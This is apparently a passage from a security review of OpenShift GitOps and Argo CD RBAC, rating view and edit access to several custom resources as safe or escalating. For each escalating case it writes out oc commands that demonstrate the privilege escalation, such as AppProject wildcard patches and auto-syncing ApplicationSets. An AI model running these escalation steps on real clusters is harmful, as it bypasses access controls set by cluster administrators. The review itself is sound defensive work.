- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/appcontroller.go#L2632-L2648
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/server/server.go#L292-L299
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/util/db/secrets.go#L26-L38
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/state.go#L344-L347
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L68-L103
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L91-L110
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L227-L268
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L35-L43
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L318-L473
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/util.go#L217-L219
- https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-cd/templates/aggregate-roles.yaml#L1-L70

## applications.argoproj.io view

**Decision:** Escalating

The controller copies data about objects in other namespaces and in cluster scope into Application status. `status.resources[]` lists group, kind, namespace and name of every managed object, including other namespaces and cluster scoped objects such as ClusterRoleBindings ([types](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2231-L2255), [state.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/state.go#L943-L952)). `status.summary` holds container images and external URLs collected from the live resource tree ([types](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2140-L2165), [appcontroller.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/appcontroller.go#L2029-L2035)). `status.operationState.syncResult.resources[]` holds per-object namespace, name and message from the last sync ([types](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L1757-L1797)). A viewer of the control-plane namespace, or of an apps-in-any-namespace source namespace, could list inventory, images and endpoints in namespaces and cluster scope their RBAC does not allow them to read (rules 5.1 and 5.2).

### Escalation path

```shell
# As carol, with only "view" in openshift-gitops (or in an apps-in-any-namespace source namespace):
oc auth can-i list clusterrolebindings             # no
oc auth can-i list deployments -n team-b           # no
oc get applications.argoproj.io -n openshift-gitops \
  -o jsonpath='{range .items[*].status.resources[*]}{.kind}{"\t"}{.namespace}{"\t"}{.name}{"\n"}{end}'
oc get applications.argoproj.io -n openshift-gitops \
  -o jsonpath='{range .items[*]}{.status.summary.images}{"\t"}{.status.summary.externalURLs}{"\n"}{end}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: applications.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["applications"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f applications.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user applications.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L1213-L1244
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2231-L2255
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L1757-L1797
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2140-L2165
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/state.go#L943-L952
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/appcontroller.go#L2029-L2035
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/appcontroller.go#L2057-L2068
- https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-cd/templates/aggregate-roles.yaml#L1-L70

## applicationsets.argoproj.io edit

**Decision:** Escalating

Every ApplicationSet produces Applications in its own namespace ([template.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/controllers/template/template.go#L66-L68)), which the application controller then syncs with its own service account. Write access to `spec.generators`, `spec.template` and `spec.templatePatch` therefore carries the full Application edit escalation. Several generators also read data or credentials from the control-plane namespace on the ApplicationSet's behalf: the `clusters` generator lists cluster Secrets there ([cluster.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/generators/cluster.go#L150-L162)), `scmProvider`/`pullRequest` `github.appSecretName` uses a GitHub App private key from a repo-creds Secret there ([scm_provider.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/generators/scm_provider.go#L307-L319), [repository_secrets.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/util/db/repository_secrets.go#L78-L84)), and the `plugin` generator reads its ConfigMap and token there ([plugin.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/generators/plugin.go#L86-L105)). This is rules 5.1 and 5.2.

### Escalation path

```shell
# Same precondition as Case A of applications edit: alice has only "edit" in team-a, the control-plane
# namespace of a namespace-scoped ArgoCD instance with the ApplicationSet controller enabled.
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1alpha1
kind: ApplicationSet
metadata:
  name: escalate
spec:
  goTemplate: true
  generators:
  - list:
      elements:
      - name: escalate
  template:
    metadata:
      name: '{{.name}}'
    spec:
      project: default
      source:
        repoURL: https://git.example.com/team-a/rbac
        path: .
        targetRevision: HEAD
      destination:
        server: https://kubernetes.default.svc
        namespace: team-a
      syncPolicy:
        automated: {}
EOF
oc auth can-i create rolebindings -n team-a        # yes, once the generated Application syncs
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: applicationsets.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["applicationsets"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f applicationsets.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user applicationsets.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L67-L82
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/controllers/template/template.go#L66-L68
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/generators/cluster.go#L150-L162
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/generators/cluster.go#L189-L198
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/generators/scm_provider.go#L307-L319
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/util/github_app/repos.go#L20-L34
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/util/db/repository_secrets.go#L78-L84
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/generators/plugin.go#L86-L105
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/services/repo_service.go#L53-L56
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/applicationset.go#L82-L111
- https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-cd/templates/aggregate-roles.yaml#L1-L70

## applicationsets.argoproj.io view

**Decision:** Safe

Reading an ApplicationSet triggers no action. Its spec is written by editors in the same namespace and holds only references to credentials, never their values: `SecretRef` is `secretName` plus `key` ([types](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L34-L37)). Its status describes only the Applications it generated, which always live in the same namespace ([template.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/controllers/template/template.go#L66-L68)). `status.resources` is built from those Applications' name, namespace, sync code and health code only ([resource_status.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/status/resource_status.go#L7-L27)). Unlike Application status, it carries no inventory of destination namespaces.

### Fields

| Field | Purpose | Why safe |
|-------|---------|----------|
| `spec.goTemplate`, `spec.goTemplateOptions` | Select Go templating and its options | Rendering flags only ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L67-L74)) |
| `spec.generators[]` (`list`, `clusters`, `git`, `scmProvider`, `clusterDecisionResource`, `pullRequest`, `matrix`, `merge`, `selector`, `plugin`) | Parameter sources for the template | Selectors, repository URLs and names of Secrets or ConfigMaps only ([generators](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L197-L211), [SecretRef](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L34-L37)) |
| `spec.template` (`metadata`, `spec` as an ApplicationSpec) | Template for generated Applications | Authored in this namespace ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L181-L194)) |
| `spec.templatePatch` | Go template patch applied to generated Applications | Authored string ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L81)) |
| `spec.syncPolicy` (`preserveResourcesOnDeletion`, `applicationsSync`) | How generated Applications are created, updated and deleted | Enum and boolean ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L138-L145)) |
| `spec.strategy` (`type`, `rollingSync.steps[]`, `deletionOrder`) | Progressive sync ordering | Label expressions and counts ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L90-L110)) |
| `spec.preservedFields` (`annotations`, `labels`) | Keys on generated Applications that are not overwritten | Key names only ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L84-L87)) |
| `spec.ignoreApplicationDifferences[]` (`name`, `jsonPointers`, `jqPathExpressions`) | Fields of generated Applications the controller does not revert | Paths only ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L149-L168)) |
| `spec.applyNestedSelectors` | Deprecated and ignored | No effect ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L75-L79)) |
| `status.conditions[]` | Controller conditions | Messages about this ApplicationSet ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L812-L828)) |
| `status.applicationStatus[]` (`application`, `message`, `status`, `step`, `targetRevisions`, `lastTransitionTime`) | Progressive sync state per generated Application | Names and revisions of Applications in the same namespace ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L902-L915)) |
| `status.resources[]`, `status.resourcesCount` | Generated Applications and their count | Name, namespace, sync code and health code of same-namespace Applications ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/status/resource_status.go#L7-L27)) |
| `status.health` | Health derived from the conditions | Status code and message only ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L823-L824)) |

### Sources

- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L54-L82
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/applicationset_types.go#L812-L825
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/status/resource_status.go#L7-L27
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/applicationset/controllers/template/template.go#L66-L68
- https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-cd/templates/aggregate-roles.yaml#L1-L70

## appprojects.argoproj.io edit

**Decision:** Escalating

Argo CD reads AppProjects only from its control-plane namespace ([informer](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/appcontroller.go#L233), [lookup](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/util/argo/argo.go#L773-L777)). They are the only policy limiting what the cluster-privileged controller does for every Application, including Applications in other source namespaces. `spec.destinations`, `spec.clusterResourceWhitelist`/`Blacklist` and `spec.namespaceResourceWhitelist`/`Blacklist` decide what may be deployed where. `spec.sourceRepos` decides which repositories, and so which stored credentials, may be used. `spec.sourceNamespaces` lets Applications in other namespaces use the project ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/app_project_types.go#L637-L643)). `spec.roles[].groups` and `policies` hand Argo CD API permissions on the project's Applications to arbitrary groups ([rbacpolicy.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/server/rbacpolicy/rbacpolicy.go#L59-L117)). An editor of the `openshift-gitops` namespace can open a project to any source namespace and any destination, including cluster scoped kinds (rules 5.1 and 5.2).

### Escalation path

```shell
# openshift-gitops has spec.sourceNamespaces: [team-a], and a cluster admin created AppProject "team-a" in
# openshift-gitops restricted to destination team-a. dave has edit on appprojects in openshift-gitops and edit in team-a.
oc patch appproject team-a -n openshift-gitops --type merge -p '{
  "spec": {
    "sourceNamespaces": ["team-a"],
    "destinations": [{"server": "*", "namespace": "*"}],
    "clusterResourceWhitelist": [{"group": "*", "kind": "*"}]
  }}'
# Applications in team-a that use project "team-a" can now deploy into any namespace and create
# cluster scoped objects (for example a ClusterRoleBinding) through the controller service account.
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: appprojects.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["appprojects"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f appprojects.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user appprojects.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2834-L2869
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/app_project_types.go#L637-L643
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/util/argo/argo.go#L773-L777
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/appcontroller.go#L233
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/server/rbacpolicy/rbacpolicy.go#L59-L117
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L318-L473
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/role.go#L223-L227
- https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-cd/templates/aggregate-roles.yaml#L1-L70

## appprojects.argoproj.io view

**Decision:** Safe

An AppProject holds only authored policy. Project role tokens are never stored: the server signs the JWT and records only `iat`, `exp` and `id` ([project.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/server/project/project.go#L125-L147), [JWTToken](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L3499-L3517)). The controller copies nothing from other namespaces or cluster scoped objects into the object; `status.jwtTokensByRole` holds the same token metadata. A viewer learns destination names, cluster API URLs and Argo CD policy strings as the project author wrote them, but no credential and no content of other namespaces.

### Fields

| Field | Purpose | Why safe |
|-------|---------|----------|
| `spec.sourceRepos` | Allowed repository URLs | URL patterns only ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2835-L2836)) |
| `spec.destinations[]` (`server`, `namespace`, `name`) | Allowed deployment targets | Authored names and URLs, no credentials ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2837-L2838)) |
| `spec.description` | Free text | Plain string ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2839-L2841)) |
| `spec.roles[]` (`name`, `description`, `policies`, `groups`, `jwtTokens[]`) | Argo CD project roles | Policy strings and group names; tokens stored as `iat`/`exp`/`id` only ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L3499-L3517)) |
| `spec.clusterResourceWhitelist[]`, `spec.clusterResourceBlacklist[]` | Cluster scoped kinds allowed or denied | Group and kind patterns ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2844-L2859)) |
| `spec.namespaceResourceWhitelist[]`, `spec.namespaceResourceBlacklist[]` | Namespaced kinds allowed or denied | Group and kind patterns ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2846-L2853)) |
| `spec.orphanedResources` (`warn`, `ignore[]`) | Orphaned resource monitoring | Boolean and group/kind/name keys ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2806-L2818)) |
| `spec.syncWindows[]` | When syncs may run | Schedules and name patterns ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2925-L2950)) |
| `spec.signatureKeys[]` (`keyID`) | GPG key IDs | Public key IDs ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2825-L2831)) |
| `spec.sourceIntegrity` | Source signature verification policy | URL patterns and key IDs ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/source_integrity.go#L8-L27)) |
| `spec.sourceNamespaces` | Namespaces whose Applications may use the project | Namespace patterns ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2860-L2861)) |
| `spec.permitOnlyProjectScopedClusters` | Restrict to project scoped clusters | Boolean ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2862-L2863)) |
| `spec.destinationServiceAccounts[]` (`server`, `namespace`, `defaultServiceAccount`) | Impersonation targets | Service account names, no tokens ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L3565-L3572)) |
| `status.jwtTokensByRole` | Issued token metadata per role | `iat`/`exp`/`id` only ([source](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/app_project_types.go#L53-L57)) |

### Sources

- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/app_project_types.go#L46-L57
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L2834-L2869
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/pkg/apis/application/v1alpha1/types.go#L3499-L3517
- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/server/project/project.go#L125-L147
- https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-cd/templates/aggregate-roles.yaml#L1-L70

## argocdcommitstatuses.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [argocdcommitstatus_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/argocdcommitstatus_editor_role.yaml#L9-L27), a ClusterRole granting create/delete/get/list/patch/update/watch on `argocdcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L23-L24). It covers the same resource and every verb of the static edit role. The source also shows an escalation (rule 5.1). The controller lists `argoproj.io` Applications that match `spec.applicationSelector` with no namespace restriction, in the local cluster and in remote clusters whose kubeconfig Secrets are in the controller namespace ([controller](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/argocdcommitstatus_controller.go#L141-L194), [kubeconfig namespace](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/cmd/main.go#L166-L170)). It writes each match's namespace, name, phase, synced SHA and cluster into `status.applicationsSelected` of the CR ([status](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/argocdcommitstatus_controller.go#L320-L371)), using its cluster-wide `applications` read permission ([rule](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/policyrules.go#L120-L132)). A namespace editor can thus enumerate Applications in other namespaces and clusters.

### Escalation path

```shell
# As a user with only namespace edit on "team-a" (a PromotionStrategy "ps" exists in team-a):
oc apply -n team-a -f - <<EOF
apiVersion: promoter.argoproj.io/v1alpha1
kind: ArgoCDCommitStatus
metadata:
  name: enumerate
spec:
  promotionStrategyRef:
    name: ps
  applicationSelector:
    matchLabels:
      app.kubernetes.io/part-of: payments
EOF
oc get argocdcommitstatus enumerate -n team-a -o jsonpath='{.status.applicationsSelected}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: argocdcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["argocdcommitstatuses"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f argocdcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user argocdcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/argocdcommitstatus_editor_role.yaml#L9-L27
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/argocdcommitstatus_controller.go#L141-L194
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/argocdcommitstatus_controller.go#L320-L371
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/argocdcommitstatus_types.go#L158-L196
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/cmd/main.go#L166-L170
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/policyrules.go#L120-L132
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## argocdcommitstatuses.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [argocdcommitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/argocdcommitstatus_viewer_role.yaml#L9-L23), a ClusterRole granting get/list/watch on `argocdcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L23-L24). It covers the same resource and every verb of the static view role. The source agrees: `status.applicationsSelected` holds names, namespaces, health and synced SHAs of Applications in other namespaces and remote clusters, collected with the controller's cluster-wide privileges ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/argocdcommitstatus_types.go#L113-L196), [controller](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/argocdcommitstatus_controller.go#L320-L371)). A namespace viewer would read data they cannot otherwise see (rule 5.1).

### Escalation path

```shell
# As a user with only namespace view on "team-a":
oc auth can-i list applications.argoproj.io -n openshift-gitops   # no
oc get argocdcommitstatuses -n team-a -o jsonpath='{range .items[*]}{.status.applicationsSelected}{"\n"}{end}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: argocdcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["argocdcommitstatuses"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f argocdcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user argocdcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/argocdcommitstatus_viewer_role.yaml#L9-L23
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/argocdcommitstatus_types.go#L113-L196
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/argocdcommitstatus_controller.go#L320-L371
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## argocds.argoproj.io edit

**Decision:** Escalating

